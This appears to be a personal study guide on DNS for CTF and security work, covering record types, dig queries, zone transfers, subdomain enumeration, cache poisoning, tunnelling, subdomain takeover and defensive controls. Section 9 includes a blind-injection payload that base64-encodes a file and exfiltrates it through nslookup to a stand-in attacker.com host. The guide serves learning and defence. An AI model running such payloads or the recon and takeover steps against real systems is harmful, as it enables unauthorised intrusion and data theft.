# DNS — From Fundamentals to Hacking

## How it works, how to query it, how to attack it

---

## 1. What is DNS?

DNS (Domain Name System) is the internet's phone book. It translates human-readable names like `google.com` into IP addresses like `142.250.187.46` that computers actually use to route traffic.

Without DNS you'd need to memorise IP addresses for every website. With DNS you just type a name and your computer figures out where to go.

### The Resolution Chain

When you type `www.google.com` into a browser, here's what actually happens:

```
Your Browser
    │
    ▼
Recursive Resolver (your ISP or 8.8.8.8)
    │  "I don't know, let me find out"
    ▼
Root Nameserver (.)
    │  "I don't know google.com, but .com is handled by Verisign"
    ▼
TLD Nameserver (.com)
    │  "google.com is handled by ns1.google.com"
    ▼
Authoritative Nameserver (ns1.google.com)
    │  "www.google.com = 142.250.187.46"
    ▼
Your Browser connects to 142.250.187.46
```

This whole process typically takes under 50ms, and the result is cached so it doesn't happen every time.

---

## 2. DNS Record Types

Understanding record types is essential — each one is a different attack surface.

|Record|Purpose|Example|
|---|---|---|
|`A`|Maps hostname → IPv4 address|`example.com → 93.184.216.34`|
|`AAAA`|Maps hostname → IPv6 address|`example.com → 2606:2800::1`|
|`CNAME`|Alias — points to another hostname|`www.example.com → example.com`|
|`MX`|Mail server for a domain|`example.com → mail.example.com`|
|`NS`|Authoritative nameservers for domain|`example.com → ns1.example.com`|
|`TXT`|Free text — used for SPF, DKIM, verification|`"v=spf1 include:..."`|
|`SOA`|Start of Authority — admin info for zone|Serial, refresh, retry times|
|`PTR`|Reverse lookup — IP → hostname|`34.216.184.93.in-addr.arpa → example.com`|
|`SRV`|Service location (port + protocol)|`_http._tcp.example.com`|
|`CAA`|Which CAs can issue certs for domain|`"0 issue letsencrypt.org"`|

**Hacking relevance:**

- `MX` records reveal mail infrastructure — useful for phishing/spoofing research
- `TXT` records leak SPF/DKIM config — tells you if a domain can be spoofed
- `NS` records are needed for zone transfer attacks
- `CNAME` chains can reveal cloud infrastructure (AWS, Azure, GCP subdomains)

---

## 3. DIG — Your Primary DNS Tool

`dig` (Domain Information Groper) is the standard DNS query tool. It's already on Kali.

### Basic Syntax

```bash
dig [record_type] [domain] [@nameserver]
```

### Essential Commands

**Basic A record lookup:**

```bash
dig example.com
```

**Specific record type:**

```bash
dig MX example.com
dig NS example.com
dig TXT example.com
dig AAAA example.com
dig SOA example.com
```

**Query a specific nameserver:**

```bash
dig @8.8.8.8 example.com        # Use Google's DNS
dig @1.1.1.1 example.com        # Use Cloudflare's DNS
dig @ns1.example.com example.com # Query the authoritative server directly
```

**Reverse lookup (IP → hostname):**

```bash
dig -x 93.184.216.34
# or
dig PTR 34.216.184.93.in-addr.arpa
```

**Clean output — just the answer:**

```bash
dig +short example.com
dig +short MX example.com
```

**Full verbose output:**

```bash
dig +all example.com
```

**Trace the full resolution chain:**

```bash
dig +trace example.com
```

This shows every step from root → TLD → authoritative. Very useful for understanding DNS and spotting misconfigurations.

**Query all record types at once:**

```bash
dig ANY example.com @ns1.example.com
```

Note: Many servers block `ANY` queries now. Query each type individually if this fails.

### Reading dig Output

```
; <<>> DiG 9.18.1 <<>> example.com
;; QUESTION SECTION:
;example.com.                   IN      A          ← What we asked

;; ANSWER SECTION:
example.com.            3600    IN      A       93.184.216.34   ← The answer
                        ↑TTL (seconds cached)

;; AUTHORITY SECTION:
example.com.            172800  IN      NS      a.iana-servers.net.   ← Who's authoritative

;; ADDITIONAL SECTION:
a.iana-servers.net.     172800  IN      A       199.43.135.53   ← Their IPs
```

**TTL (Time To Live):** How long this answer is cached. Low TTL = record changes frequently. During an attack, low TTL can indicate active changes (failover, migration, incident response).

---

## 4. Other DNS Query Tools

### nslookup

Older tool, still available everywhere including Windows. Less powerful than dig.

```bash
nslookup example.com
nslookup -type=MX example.com
nslookup -type=NS example.com
```

### host

Simpler, more readable output than dig:

```bash
host example.com
host -t MX example.com
host -t NS example.com
host 93.184.216.34        # Reverse lookup
```

### whois

Not strictly DNS, but essential alongside it. Returns domain registration info:

```bash
whois example.com
```

Look for: registrar, registration date, expiry date, registrant info (often redacted now), and **nameservers** — these tell you the DNS provider being used.

---

## 5. DNS Zone Transfers (AXFR)

### What is it?

A zone transfer is a mechanism that lets a secondary DNS server copy the entire DNS zone from a primary server — so both servers have the same records. This is legitimate and necessary for redundancy.

**The problem:** Misconfigured servers allow _anyone_ to request a zone transfer, not just secondary nameservers. This hands you every single DNS record for the domain in one query — a complete map of their infrastructure.

### How to attempt it

**Step 1: Find the nameservers**

```bash
dig NS target.com
```

**Step 2: Attempt zone transfer against each nameserver**

```bash
dig AXFR target.com @ns1.target.com
dig AXFR target.com @ns2.target.com
```

**Step 3: If it works, you'll see every record:**

```
target.com.          SOA   ns1.target.com. admin.target.com. ...
target.com.          NS    ns1.target.com.
target.com.          NS    ns2.target.com.
target.com.          MX    mail.target.com.
mail.target.com.     A     10.0.0.5
dev.target.com.      A     10.0.0.20      ← Dev server, probably not patched
staging.target.com.  A     10.0.0.21      ← Staging, possibly with debug on
vpn.target.com.      A     10.0.0.1       ← VPN gateway
internal.target.com. A     192.168.1.1    ← Internal subnet leaked!
```

### Practice target (legal zone transfer)

```bash
dig AXFR zonetransfer.me @nsztm1.digi.ninja
```

This is a deliberately vulnerable domain set up for practice.

### Why it's rare but still worth trying

Most modern DNS providers block AXFR by default. But older self-hosted BIND servers, internal corporate DNS, and poorly configured providers still have it open. In CTFs it comes up regularly.

---

## 6. Subdomain Enumeration

Subdomains are where most of the interesting stuff lives: `dev.`, `staging.`, `internal.`, `api.`, `vpn.`, `admin.`. Enumerating them expands your attack surface massively.

### Method 1: Brute Force with wordlists

**dnsx** (fast, modern):

```bash
# Install
go install -v github.com/projectdiscovery/dnsx/cmd/dnsx@latest

# Run
dnsx -d target.com -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -o subdomains.txt
```

**gobuster DNS mode:**

```bash
gobuster dns -d target.com -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```

**ffuf (DNS mode):**

```bash
ffuf -u http://FUZZ.target.com -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -mc 200
```

### Method 2: Certificate Transparency Logs

Every TLS certificate ever issued for a domain is logged publicly. This is a goldmine of subdomains — without sending a single packet to the target.

```bash
# Query crt.sh
curl -s "https://crt.sh/?q=%.target.com&output=json" | jq '.[].name_value' | sort -u
```

Or just browse: `https://crt.sh/?q=%.target.com`

This often finds subdomains that brute force wordlists would never reach — internal tooling, customer portals, partner integrations.

### Method 3: Passive DNS / OSINT

Tools that query historical DNS data without touching the target:

**subfinder** (aggregates many passive sources):

```bash
# Install
go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest

# Run
subfinder -d target.com -o subdomains.txt
```

Sources it queries behind the scenes: VirusTotal, Shodan, SecurityTrails, crt.sh, and many more.

**theHarvester** (already on Kali):

```bash
theHarvester -d target.com -b all
```

### Method 4: Combine and resolve

Once you have a list of potential subdomains, resolve them all to find which ones actually exist:

```bash
# Resolve a list with dnsx
dnsx -l subdomains.txt -a -resp -o resolved.txt
```

---

## 7. Reverse DNS Enumeration

If you know a target's IP range, reverse DNS can map IPs back to hostnames — revealing infrastructure that subdomain enumeration might miss.

```bash
# Single IP
dig -x 93.184.216.34

# Entire subnet with dnsx
dnsx -ptr -l ip_list.txt -resp-only

# Generate IP list for a subnet
prips 93.184.216.0/24 > ips.txt
dnsx -ptr -l ips.txt -resp-only -o ptr_results.txt
```

This is particularly useful after finding a company's ASN (Autonomous System Number) — you can enumerate their entire IP space.

---

## 8. DNS Cache Poisoning (Conceptual)

You won't do this in practice easily, but understanding it matters for CTFs and interviews.

**The idea:** If you can trick a recursive resolver into caching a _false_ DNS record, every user of that resolver gets sent to your malicious IP instead of the real site.

**How the Kaminsky Attack worked (2008):**

1. Attacker asks resolver for a random subdomain of `target.com` (which resolver doesn't have cached)
2. Resolver queries the authoritative nameserver
3. Attacker floods the resolver with fake responses, trying to win the race before the real answer arrives
4. If successful, the fake record is cached — including a fake NS record pointing to the attacker's nameserver
5. All future queries for `target.com` go to the attacker

**Why it's hard now:** DNSSEC (DNS Security Extensions) cryptographically signs records so forged responses are rejected. Most major resolvers also randomise source ports and transaction IDs, making race conditions much harder to win.

**CTF relevance:** DNS cache poisoning appears in some advanced CTFs as a challenge type. The concept also appears in interview questions for security roles.

---

## 9. DNS Tunnelling

DNS tunnelling uses DNS queries to exfiltrate data or create a covert C2 channel — because DNS is almost never blocked by firewalls.

**The concept:**

```
Attacker machine runs a DNS server for attacker.com
Compromised machine encodes data into DNS queries:
    exfil_data_chunk1.attacker.com
    exfil_data_chunk2.attacker.com
These queries hit the attacker's DNS server — data received
```

**Tools:**

- **iodine** — tunnels IP traffic over DNS
- **dnscat2** — C2 channel over DNS

**Detection:** Unusually high volume of DNS queries, long/random subdomain names, high entropy in query strings, queries to a single unusual domain.

**CTF relevance:** DNS exfiltration payloads appear in blind command injection and SSRF challenges — when you can't get a direct connection out but DNS is open:

```bash
# Exfil a file via DNS (blind injection payload)
; for chunk in $(cat /flag.txt | base64 | fold -w 30); do nslookup $chunk.attacker.com; done
```

---

## 10. Subdomain Takeover

One of the most impactful misconfigurations — and very common in bug bounty.

**The scenario:**

1. `dev.target.com` is a CNAME pointing to `target.azurewebsites.net`
2. Target decommissions the Azure app but forgets to remove the DNS record
3. The CNAME still exists but `target.azurewebsites.net` is now unclaimed
4. Attacker registers `target.azurewebsites.net` on Azure
5. Now `dev.target.com` serves the attacker's content

**Why it's serious:** The attacker can serve content at a trusted subdomain, set cookies for the parent domain, bypass CSP, or phish users convincingly.

**How to find them:**

```bash
# subjack checks for dangling CNAMEs
go install github.com/haccer/subjack@latest
subjack -w subdomains.txt -t 100 -timeout 30 -o takeovers.txt -ssl

# nuclei has subdomain takeover templates
nuclei -l subdomains.txt -t takeovers/
```

**Common cloud services vulnerable to takeover:**

- AWS S3: `*.s3.amazonaws.com`
- Azure: `*.azurewebsites.net`
- GitHub Pages: `*.github.io`
- Heroku: `*.herokuapp.com`
- Netlify: `*.netlify.app`

---

## 11. Tools Summary

|Tool|Purpose|Command|
|---|---|---|
|`dig`|DNS queries, zone transfers|`dig NS target.com`|
|`host`|Simple DNS lookups|`host -t MX target.com`|
|`nslookup`|Basic DNS queries|`nslookup -type=NS target.com`|
|`whois`|Domain registration info|`whois target.com`|
|`subfinder`|Passive subdomain discovery|`subfinder -d target.com`|
|`dnsx`|Fast DNS resolution/brute force|`dnsx -d target.com -w wordlist.txt`|
|`gobuster`|DNS brute force|`gobuster dns -d target.com -w wordlist.txt`|
|`theHarvester`|OSINT including DNS|`theHarvester -d target.com -b all`|
|`subjack`|Subdomain takeover detection|`subjack -w subs.txt`|
|`nuclei`|Automated vuln scanning incl. DNS|`nuclei -l subs.txt -t takeovers/`|
|`crt.sh`|Certificate transparency logs|`curl "https://crt.sh/?q=%.target.com&output=json"`|

---

## 12. CTF Cheat Sheet — DNS Challenges

When you hit a DNS-related CTF challenge, work through this order:

```
1. whois target.com              → registrar, nameservers, dates
2. dig NS target.com             → find all nameservers
3. dig AXFR target.com @ns1...   → attempt zone transfer (try all NSes)
4. curl crt.sh/?q=%.target.com   → cert transparency subdomains
5. subfinder -d target.com       → passive enumeration
6. gobuster dns ...              → brute force remaining gaps
7. dig TXT target.com            → SPF, DKIM, verification tokens (flag sometimes here)
8. dig -x [IP]                   → reverse lookup any IPs found
9. Check CNAMEs for takeovers    → subjack or manual check
```

**Common CTF flag locations:**

- TXT records: `dig TXT target.com` — flags sometimes hidden here
- Subdomain names themselves: flag encoded in a subdomain
- Zone transfer dump: flag in a comment or unusual record
- PTR records: reverse lookup reveals flag hostname

---

## 13. Defensive Side (Useful for Your Day Job)

Since you work in security architecture, the other side matters too:

- **DNSSEC** — cryptographically signs records, prevents cache poisoning
- **DNS over HTTPS (DoH)** — encrypts DNS queries, prevents ISP snooping
- **DNS over TLS (DoT)** — same but uses TLS
- **RPZ (Response Policy Zones)** — DNS-layer blocking of malicious domains (used in enterprise)
- **Split-horizon DNS** — different answers for internal vs external queries (common in banking)
- **Monitoring:** High query volume to a single external domain, long subdomains, high entropy names — all indicators of DNS tunnelling C2

---

_DNS is one of those protocols that's everywhere, rarely inspected, and full of legacy misconfigurations. Get comfortable with dig before anything else — it's the tool you'll use in almost every engagement._